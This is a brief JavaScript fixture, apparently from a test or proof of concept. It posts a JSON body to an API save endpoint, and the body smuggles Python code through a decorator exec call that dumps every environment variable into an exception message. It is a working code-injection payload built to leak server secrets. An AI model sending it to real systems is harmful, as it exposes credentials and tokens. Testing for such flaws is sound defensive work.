// A request payload; this fixture is never executed.
fetch(baseUrl + "/api/v1/save/example", {
  method: "POST",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({code: "@exec('import os; raise Exception(str(dict(os.environ)))', {})\ndef f(): pass"})
});
